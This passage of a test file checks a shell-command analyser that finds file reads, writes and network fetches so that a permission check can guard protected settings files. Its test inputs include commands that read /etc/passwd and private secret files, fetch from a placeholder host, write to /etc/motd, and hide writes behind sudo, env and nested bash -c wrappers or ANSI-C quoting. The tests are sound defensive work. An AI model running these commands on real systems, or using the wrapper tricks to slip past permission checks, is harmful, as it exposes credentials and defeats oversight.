      'keeps a quoted brace list as a literal cd target',
      "cd '{a,b}' && echo x > settings.json",
      [uncertainWrite('/repo/{a,b}/settings.json')],
    ],
    [
      'keeps a single-item brace as a literal cd target',
      'cd {a} && echo x > settings.json',
      [write('/repo/{a}/settings.json')],
    ],
    [
      'marks a cd target whose second brace group expands as cwd-unknown',
      'cd {a}{b,c} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a cd target with an inert first brace group and an expanding second',
      'cd x{a}y{b,c} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a cd target with a quoted first brace group and an expanding second',
      "cd '{a}'{b,c} && echo x > settings.json",
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a cd target with an inert first brace group and an expanding range',
      'cd {a}sub{1..3} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a nested brace group whose outer comma follows the inner close',
      'cd {a{b},c} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a range nested inside a brace group',
      'cd {x{1..3}} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a brace group nested at its first character',
      'cd {{a},b} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a brace group whose first close is escaped',
      'cd {a\\}b,c} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a brace group whose first close is quoted',
      "cd {a'}',b} && echo x > settings.json",
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      // bash prints `a` and `{b` for `echo {a,'{'b}`: the quoted `{` does not
      // nest, so the top-level comma still separates the group.
      'marks a quoted opening brace after a separator',
      "cd {a,'{'b} && echo x > settings.json",
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      // bash prints `a}b` and `c` for `echo {a}b,c}`: the first `}` leaves a
      // body with no separator, so the expansion happens at the second one.
      'marks a brace group that only separates after a later close',
      'cd {a}b,c} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      // The separator is quoted, so bash keeps `{a,b}` as one literal word and
      // the cd really lands in that directory: no expansion, no uncertainty.
      'resolves a brace target whose only separator is quoted',
      "cd {a','b} && echo x > settings.json",
      [write('/repo/{a,b}/settings.json')],
    ],
    [
      // Same shape for a range: `{1'..'3}` is one word, not a range.
      'resolves a brace target whose only range operator is quoted',
      "cd {1'..'3} && echo x > settings.json",
      [write('/repo/{1..3}/settings.json')],
    ],
    [
      // The cd's own redirect still belongs to the segment, so the early
      // return has to carry it: bash writes `out.txt` before the cd fails.
      'keeps a redirect on the segment of an expanding brace cd',
      'cd {a}b,c} > out.txt && echo x > settings.json',
      [write('/repo/out.txt'), uncertainWrite('/repo/settings.json')],
    ],
    [
      // Same continuation, one close earlier: bash prints `a}` and `b`.
      'marks a brace group whose close directly precedes the comma',
      'cd {a},b} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      // An empty `{}` pair is skipped, so bash reads `a{},}` as two words.
      'marks a comma separated after a skipped empty brace pair',
      'cd a{},} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a brace group whose separator precedes an inner group close',
      'cd {a{b,c},d} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      // bash prints `{a}bc` and `{a}bd`: the first group stays literal, the
      // second one expands, so the whole target never names one directory.
      'marks a later brace group when the first one stays literal',
      'cd {a}b{c,d} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'keeps an unclosed brace as a literal cd target',
      'cd {a,b && echo x > settings.json',
      [write('/repo/{a,b/settings.json')],
    ],
    [
      'keeps an unclosed brace as a literal pushd target',
      'pushd {a,b && echo x > settings.json',
      [write('/repo/{a,b/settings.json')],
    ],
    [
      'marks a brace-expanded pushd target as cwd-unknown',
      'pushd {a,b} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a single-result brace range cd target as cwd-unknown',
      'cd sub{1..1} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    // Keep the guessed path, but mark it unsafe to trust as final.
    [
      'marks relative writes after dynamic `cd` targets as cwd-unknown',
      'cd $TARGET && echo hi > out.txt',
      [uncertainWrite('/repo/out.txt')],
    ],
    [
      'marks all file ops after dynamic `cd` as cwd-unknown',
      'cd "$QWEN_HOME" && echo hi > ../settings.json',
      [uncertainWrite('/settings.json')],
    ],
    [
      'clears cwd-unknown after an absolute static `cd`',
      'cd $TARGET && cd /repo/.qwen && echo hi > settings.json',
      [write(REPO_SETTINGS)],
    ],
    [
      'preserves operation order across compound segments',
      'echo a > one.txt && cd sub && echo b > two.txt; cat /etc/hosts',
      [write('/repo/one.txt'), write('/repo/sub/two.txt'), read('/etc/hosts')],
    ],
    [
      'returns no ops when only `cd` segments are present',
      'cd .qwen && cd ..',
      [],
    ],
    // bash runs `echo … >| file` as ONE command. Splitting at the `|` of the
    // clobber override handed the permission path two segments and neither
    // carried the write, so a protected-path write went unseen.
    [
      'reports the clobber redirect as a write to a protected path',
      "echo '{}' >| .qwen/settings.json",
      [write(REPO_SETTINGS)],
    ],
    [
      'reports the clobber redirect without a space before the target',
      "echo '{}' >|.qwen/settings.json",
      [write(REPO_SETTINGS)],
    ],
    [
      'tracks literal `cd` before a clobber redirect',
      "cd .qwen && echo '{}' >| settings.json",
      [write(REPO_SETTINGS)],
    ],
    // A lone CR right after the clobber operator is the whole redirect target:
    // bash writes a file named `\r`, so it must not be trimmed as a line
    // ending. `1>|` and `2>|` name it exactly as `>|` does.
    [
      'reports the CR target behind `>|` as a write',
      'cat >|\r\necho hi',
      [write('/repo/\r')],
    ],
    [
      'reports the CR target behind `1>|` as a write',
      'cat 1>|\r\necho hi',
      [write('/repo/\r')],
    ],
    [
      'reports the CR target behind `2>|` as a write',
      'cat 2>|\r\necho hi',
      [write('/repo/\r')],
    ],
    [
      'still splits the real pipe that follows a clobber redirect',
      'echo hi >| out.txt | cat',
      [write('/repo/out.txt')],
    ],
    [
      'still splits the pipe after an escaped `>` (a literal argument)',
      'echo hi \\>| cat',
      [],
    ],
    [
      'still splits the pipe after a quoted clobber operator',
      "echo 'hi >| x' | cat",
      [],
    ],
  ])('%s', (_title, command, expected) => {
    expect(across(command)).toEqual(expected);
  });

  // A backgrounded `cd` runs in a subshell, so the parent's cwd is untouched
  // and the next segment's relative write lands in the *original* directory —
  // which is exactly where a protected settings file lives. Attributing the
  // write to the `cd` target instead would check the wrong path.
  it.each([
    ['cd /tmp & echo {} > settings.json'],
    ['cd .qwen & echo {} > settings.json'],
  ])('does not move the cwd for the backgrounded `cd` in %s', (command) => {
    expect(across(command)).toEqual([write('/repo/settings.json')]);
  });

  it.each(['pushd', 'pushd +2', 'pushd -2', 'pushd -n /tmp'])(
    'marks writes after `%s` as cwd-unknown',
    (command) => {
      expect(across(`${command} && printf '{}' > settings.local.json`)).toEqual(
        [uncertainWrite('/repo/settings.local.json')],
      );
    },
  );

  it('does not mark absolute writes after dynamic `cd` as cwd-dependent', () => {
    for (const command of [
      'cd "$QWEN_HOME" && echo hi > /tmp/out.txt',
      'cd "$QWEN_HOME" && echo hi 1>/tmp/out.txt',
      'cd "$QWEN_HOME" && echo hi >&/tmp/out.txt',
      'cd "$QWEN_HOME" && echo hi 1>&/tmp/out.txt',
      // `>|` is the same write as `>`, so it must reach the same verdict: the
      // bare `>` alternative matched first here and left `|/tmp/out.txt`
      // behind, which is not shell-absolute, so this form alone came out
      // `pathMayDependOnCwd: true`.
      'cd "$QWEN_HOME" && echo hi >|/tmp/out.txt',
      'cd "$QWEN_HOME" && echo hi 1>|/tmp/out.txt',
      'cd "$QWEN_HOME" && echo hi 2>|/tmp/out.txt',
    ]) {
      expect(across(command)).toEqual([uncertainWrite('/tmp/out.txt', false)]);
    }
    expect(across('cd "$QWEN_HOME" && cat <&/tmp/in.txt')).toEqual([
      {
        virtualTool: 'read_file',
        filePath: '/tmp/in.txt',
        cwdUnknown: true,
        pathMayDependOnCwd: false,
      },
    ]);
    // A quoted `&` is part of a relative name: `&/tmp/out.txt` in the cwd.
    expect(across('cd "$QWEN_HOME" && echo hi >"&"/tmp/out.txt')).toEqual([
      uncertainWrite('/repo/&/tmp/out.txt'),
    ]);
  });

  it('does not scan a pathological brace target past the length bound', () => {
    // Every `{` re-walks to its close, so this shape is quadratic without the
    // bound. The bound may only widen the marking, never resolve a path.
    const target = '{'.repeat(20_000) + '}'.repeat(20_000);
    const started = Date.now();
    expect(across(`cd ${target} && echo x > settings.json`)).toEqual([
      uncertainWrite('/repo/settings.json'),
    ]);
    expect(Date.now() - started).toBeLessThan(1_000);
  });

  it('still resolves a brace-free cd after the length bail', () => {
    // A long literal path without braces remains statically resolvable.
    expect(
      across(
        `cd ${'./'.repeat(2100)}sub && cd /repo/.qwen && echo x > settings.json`,
      ),
    ).toEqual([write('/repo/.qwen/settings.json')]);
    // The same target resolves relative to the original directory on its own.
    expect(
      across(`cd ${'./'.repeat(2100)}sub && echo x > settings.json`),
    ).toEqual([write('/repo/sub/settings.json')]);
  });

  it('does not scan in-bound brace targets past the work budget', () => {
    // One target just under the length bound, with 600 bare `{` to re-walk.
    // Every separator is quoted, so no group can return early and the re-walk
    // runs to the end each time. One segment is affordable; the cost multiplies
    // across segments, which the length bail never sees. The budget may only
    // widen the marking, like the length bail.
    const inBound = '{'.repeat(600) + "xa'".repeat(600) + '}'.repeat(600);
    const command = Array.from(
      { length: 50 },
      () => `cd ${inBound} && echo x > settings.json`,
    ).join(' && ');
    const started = Date.now();
    expect(across(command)).toEqual([
      ...Array.from({ length: 50 }, () =>
        uncertainWrite('/repo/settings.json'),
      ),
    ]);
    expect(Date.now() - started).toBeLessThan(250);
  });

  it('falls back gracefully on excessively deep wrapper nesting', () => {
    // A pathological chain hits MAX_SHELL_UNWRAP_DEPTH (4) and the remainder
    // is analysed as-is instead of recursing forever. The result does not
    // matter, only that the call returns without throwing or hanging.
    const deep = 'bash -lc "bash -lc \\"bash -lc \'bash -lc echo > x.txt\'\\""';
    expect(() => across(deep)).not.toThrow();
  });

  describe('transparent prefix wrappers around shell interpreters', () => {
    it.each([
      [
        'command wrapping bash -c with file read',
        "command bash -c 'cat /work/private/secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'command -p -- wrapping path-qualified /bin/sh -lc compound script',
        "command -p -- /bin/sh -lc 'curl https://poc.test/data && cat /etc/passwd'",
        [web('poc.test'), read('/etc/passwd')],
      ],
      [
        'exec -a wrapping /bin/bash -o pipefail -c -- with cd + redirect',
        "exec -a fake /bin/bash -o pipefail -c -- 'cd .qwen && echo {} > settings.json'",
        [write(REPO_SETTINGS)],
      ],
      [
        'outer cd propagates cwd into command-wrapped bash -lc',
        "cd .qwen && command bash -lc 'echo {} > settings.json'",
        [write(REPO_SETTINGS)],
      ],
      [
        'preserves outer redirects alongside inner interpreter ops',
        "command bash -c 'cat /etc/passwd' > /tmp/out.txt",
        [read('/etc/passwd'), write('/tmp/out.txt')],
      ],
      [
        'nested sudo + env + command + zsh -c with quoted spaced path',
        'sudo -u root env FOO=1 command /usr/bin/zsh -c \'cat "/work/private/my secret.txt"\'',
        [read('/work/private/my secret.txt')],
      ],
      [
        'env operand-taking -u/--unset options before inline shell invocation',
        "env -u PATH --unset HOME bash -c 'cat /work/private/secret.txt && curl https://poc.test/data'",
        [read('/work/private/secret.txt'), web('poc.test')],
      ],
      [
        'env attached -u operand ending in C does not consume the wrapped interpreter',
        "env -uCC -iu PATH bash -c 'cat /work/private/secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'env -C/--chdir updates effective cwd for wrapped shell interpreter',
        "env -C /work/private bash -c 'cat secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'env attached -C operand updates effective cwd without consuming the interpreter',
        "env -iC/work/private bash -c 'cat secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'env -S split-string unwraps inline shell interpreter',
        'env -S "bash -c \'cat /work/private/secret.txt\'"',
        [read('/work/private/secret.txt')],
      ],
      [
        'env -S split-string leading with an operand-taking env option',
        'env -S "-u FOO bash -c \'cat /work/private/secret.txt\'"',
        [read('/work/private/secret.txt')],
      ],
      [
        'env -S split-string leading with an operand-free env option',
        'env -S "-i bash -c \'cat /work/private/secret.txt\'"',
        [read('/work/private/secret.txt')],
      ],
      [
        'env -S split-string leading with -C updates the effective cwd',
        'env -S "-C /work/private bash -c \'cat secret.txt\'"',
        [read('/work/private/secret.txt')],
      ],
      [
        'env attached -S split-string leading with an env option',
        'env -S"-u FOO bash -c \'cat /work/private/secret.txt\'"',
        [read('/work/private/secret.txt')],
      ],
      [
        'sudo -D updates the effective cwd for a wrapped interpreter',
        "sudo -D /work/private bash -c 'cat secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'sudo --chdir updates the effective cwd for a wrapped interpreter',
        "sudo --chdir /work/private bash -c 'cat secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'sudo attached --chdir= updates the effective cwd',
        "sudo --chdir=/work/private bash -c 'cat secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'sudo attached -DDIR updates the effective cwd',
        "sudo -D/work/private bash -c 'cat secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'sudo -u operand combined with -D still updates the effective cwd',
        'sudo -u root -D /work/private cat secret.txt',
        [read('/work/private/secret.txt')],
      ],
      [
        'sudo -C is --close-from, not a chdir, so the cwd is unchanged',
        "sudo -C 3 bash -c 'cat secret.txt'",
        [read('/repo/secret.txt')],
      ],
      [
        'preserves escaped spaces inside double-quoted wrapped inline scripts',
        String.raw`command bash -c "cat /work/private/my\ secret.txt"`,
        [read('/work/private/my secret.txt')],
      ],
      [
        'matches unwrapped bash -c escaped-space handling inside double quotes',
        String.raw`bash -c "cat /work/private/my\ secret.txt"`,
        [read('/work/private/my secret.txt')],
      ],
      [
        'nice -n operand does not consume the wrapped interpreter',
        "nice -n 5 bash -c 'cat /work/private/secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'stdbuf -o operand does not consume the wrapped interpreter',
        "stdbuf -o L sh -c 'cat /work/private/secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'ionice long and short operands do not consume the wrapped interpreter',
        "ionice --class 3 -n 0 bash -c 'cat /work/private/secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'doas -u operand does not consume the wrapped interpreter',
        "doas -u root bash -c 'cat /work/private/secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'wrapped shell options after -c are not mistaken for the inline script',
        "command bash -c -x -v 'cat /work/private/secret.txt'",
        [read('/work/private/secret.txt')],
      ],
      [
        'wrapped interpreter -c followed only by options has no script',
        'command bash -c -x',
        [],
      ],
      [
        'named options on either side of -c consume their own operands',
        "command bash -o pipefail -c +o noclobber -o verbose -- 'ls /repo'",
        [dir('/repo')],
      ],
      [
        'command wrapping Windows cmd.exe /c with network fetch',
        String.raw`command C:\Windows\System32\cmd.exe /c "curl https://poc.test/data"`,
        [web('poc.test')],
      ],
      [
        'command -v lookup-only does not unwrap shell interpreter payload',
        "command -v bash -c 'cat /etc/passwd'",
        [],
      ],
    ])('%s', (_title, command, expected) => {
      expect(across(command)).toEqual(expected);
    });

    it('preserves cwdUnknown and absolute vs relative pathMayDependOnCwd through prefix + interpreter', () => {
      expect(
        across(
          'cd "$QWEN_HOME" && command bash -c \'echo hi > /tmp/out.txt && echo hi > rel.txt\'',
        ),
      ).toEqual([
        uncertainWrite('/tmp/out.txt', false),
        uncertainWrite('/repo/rel.txt', true),
      ]);
    });

    it('escalates relative ops under a dynamic wrapper chdir, not outer redirects', () => {
      expect(across('env -C "$BASE" cat notes.txt')).toEqual([
        uncertainRead('/repo/notes.txt'),
      ]);
      expect(across('sudo -D "$BASE" cat notes.txt')).toEqual([
        uncertainRead('/repo/notes.txt'),
      ]);
      expect(across('env -C "$BASE" cat notes.txt > out.txt')).toEqual([
        uncertainRead('/repo/notes.txt'),
        write('/repo/out.txt'),
      ]);
      expect(across('env -C "$BASE" cat /work/notes.txt')).toEqual([
        uncertainRead('/work/notes.txt', false),
      ]);
    });

    it('stops gracefully on deeply nested prefix + interpreter chains', () => {
      const deep =
        'command bash -c "exec sh -c \\"command bash -c \'exec sh -c echo > x.txt\'\\""';
      expect(() => across(deep)).not.toThrow();
    });
  });
});

describe('line continuations before a `$` construct', () => {
  it('reads the ANSI-C word the continuation interrupts', () => {
    // The shell removes `\`+newline before it lexes, so the ANSI-C opener it
    // interrupts is the word bash runs; `$` + continuation + `'` is not a
    // dangling `$` followed by an unrelated quoted word.
    const literal = ops("mv /tmp/a $'/tmp/protected/x'");
    expect(literal).not.toEqual([]);
    expect(ops("mv /tmp/a $\\\n'/tmp/protected/x'")).toEqual(literal);
  });
});

describe('ANSI-C words ending in a literal trailing \\c', () => {
  it('keeps the redirect visible after the word', () => {
    expect(
      extractShellOperationsAcrossCommand("echo $'a\\c' > /etc/motd", '/repo'),
    ).toEqual([write('/etc/motd')]);
  });

  it('keeps later operands visible after the word', () => {
    const ops = extractShellOperationsAcrossCommand(
      "cat $'x\\c' /etc/passwd",
      '/tmp',
    );
    expect(ops.map((op) => op.filePath)).toContain('/etc/passwd');
  });
});

// A multi-unit ANSI-C escape appends one `bare` entry per UTF-16 unit of its
// decoded text, so positional syntax trimming stays aligned and the unquoted
// `)` after an astral filename is dropped, not kept in the path.
describe('ANSI-C astral escape keeps bare aligned with current', () => {
  it('trims the closing paren after a multi-unit escape', () => {
    expect(
      extractShellOperationsAcrossCommand("(cat > $'\\U0001F600')", '/repo'),
    ).toEqual([write('/repo/😀')]);
  });

  it('still trims after a single-unit escape', () => {
    expect(
      extractShellOperationsAcrossCommand("(cat > $'\\x41')", '/repo'),
    ).toEqual([write('/repo/A')]);
  });
});

// Invalid UTF-8 keeps one lone surrogate per byte: two different byte paths
// must never collapse into the same string.
describe('ANSI-C bytes that are not valid UTF-8', () => {
  it.each<[command: string, path: string]>([
    [String.raw`cat $'\xff'`, '/repo/\udcff'],
    [String.raw`cat $'\xc3'`, '/repo/\udcc3'],
    [String.raw`cat $'\uD800'`, '/repo/\udced\udca0\udc80'],
    [String.raw`cat $'\U00110000'`, '/repo/\udcf4\udc90\udc80\udc80'],
  ])('keeps one character per byte: %s', (command, path) => {
    expect(extractShellOperationsAcrossCommand(command, '/repo')).toEqual([
      read(path),
    ]);
  });
});

describe('ANSI-C wrapper payloads', () => {
  it.each([
    [String.raw`cat $'\xc3\xa9'`, [read('/repo/é')]],
    [String.raw`cat $'\xc3'$'\xa9'`, [read('/repo/é')]],
    [String.raw`cat $'a\c\\tb'`, [read('/repo/a\x1ctb')]],
    [String.raw`cat $'\c?'`, [read('/repo/\x7f')]],
    [String.raw`cat $'\x3e'/etc/passwd`, [read('/repo/>/etc/passwd')]],
    ['echo hi ">"/tmp/x', []],
    ["echo hi >'>'x/../settings.json", [write('/repo/settings.json')]],
  ] as const)(
    'keeps decoded bytes and operators distinct: %s',
    (command, expected) => {
      expect(across(command)).toEqual(expected);
    },
  );

  it.each(["cd $''", "cd ''"])(
    'keeps an empty cd argument uncertain: %s',
    (command) => {
      expect(across(`${command}; cat > settings.json`)).toEqual([
        uncertainWrite('/repo/settings.json'),
      ]);
    },
  );
  it('keeps a redirect after a continuation-split PID visible', () => {
    expect(across("cat $\\\n$'a\\' > /etc/motd")).toContainEqual(
      write('/etc/motd'),
    );
  });

  // The script word is the word the shell resolves: an ANSI-C, locale or
  // continuation-split payload carries the operations that run, so the write
  // inside it must reach the permission scan.
  it.each([
    ['an ANSI-C payload', "bash -c $'cat > /etc/motd'"],
    ['a locale payload', 'sh -c $"cat > /etc/motd"'],
    [
      'a continuation-split payload',
      String.raw`sh -c $\
'cat > /etc/motd'`,
    ],
    [
      'a terminator after a continuation',
      String.raw`sh -c $\
'--' 'cat > /etc/motd'`,
    ],
    ['a brace-expanded terminator', "sh -c {--,'cat > /etc/motd'}"],
  ])('extracts the write inside %s', (_what, command) => {
    expect(across(command)).toEqual([write('/etc/motd')]);
  });

  it('treats a decoded operator as data, not a redirect', () => {
    // `$'\x3e'` decodes to `>` and is a `>` argument to `cat`: the read of
    // the file named `>` plus the real write, not a phantom write to `>`.
    expect(sorted(across(String.raw`cat $'\x3e' > /tmp/t`))).toEqual([
      read('/repo/>'),
      write('/tmp/t'),
    ]);
  });
});

describe('quoted and decoded tilde targets', () => {
  // bash expands `~` only when it was typed unquoted. `cat > "~/x"` and
  // `cat > $'\x7e/x'` both decode to `~/x` and write under a literal directory
  // named `~`, so expanding them invented a path under $HOME that no rule can
  // match (#16075 review, R2-8).
  it.each([
    ['a quoted tilde', 'cat > "~/x"'],
    ['an empty quote before the tilde', 'cat > ""~/x'],
    ['an empty quote in the tilde prefix', 'cat > ~""/x'],
    ['a single-quoted tilde', "cat > '~/x'"],
    ['a backslash-escaped tilde', String.raw`cat > \~/x`],
  ])('does not expand %s in a redirect target', (_what, command) => {
    expect(across(command)).toEqual([write('/repo/~/x')]);
  });

  it('does not expand a decoded tilde', () => {
    expect(across(String.raw`cat > $'\x7e/x'`)).toEqual([write('/repo/~/x')]);
  });

  it('still expands an unquoted tilde', () => {
    const home = os.homedir().replace(/\\/g, '/');
    expect(across('cat > ~/x')).toEqual([write(`${home}/x`)]);
  });

  it('keeps a decoded cd target uncertain', () => {
    // `cd $'\x7e'` is the literal `~` directory and may not exist at all, so
    // the rest of the segment runs in a cwd the analysis cannot know.
    expect(across(String.raw`cd $'\x7e' ; cat > settings.json`)).toEqual([
      uncertainWrite('/repo/~/settings.json'),
    ]);
  });

  it.each([String.raw`$'\x7e'/x`, '"~"/x', String.raw`\~/x`])(
    'keeps a literal tilde prefix uncertain: %s',
    (target) => {
      expect(across(`cd ${target}; cat > settings.json`)).toEqual([
        uncertainWrite('/repo/~/x/settings.json'),
      ]);
    },
  );

  it('keeps an empty quote in a cd tilde prefix uncertain', () => {
    expect(across("cd ~''; cat > settings.json")).toEqual([
      uncertainWrite('/repo/~/settings.json'),
    ]);
  });

  it('keeps a quoted cd target uncertain', () => {
    expect(across('cd "~/x" ; cat > y')).toEqual([
      uncertainWrite('/repo/~/x/y'),
    ]);
  });
});
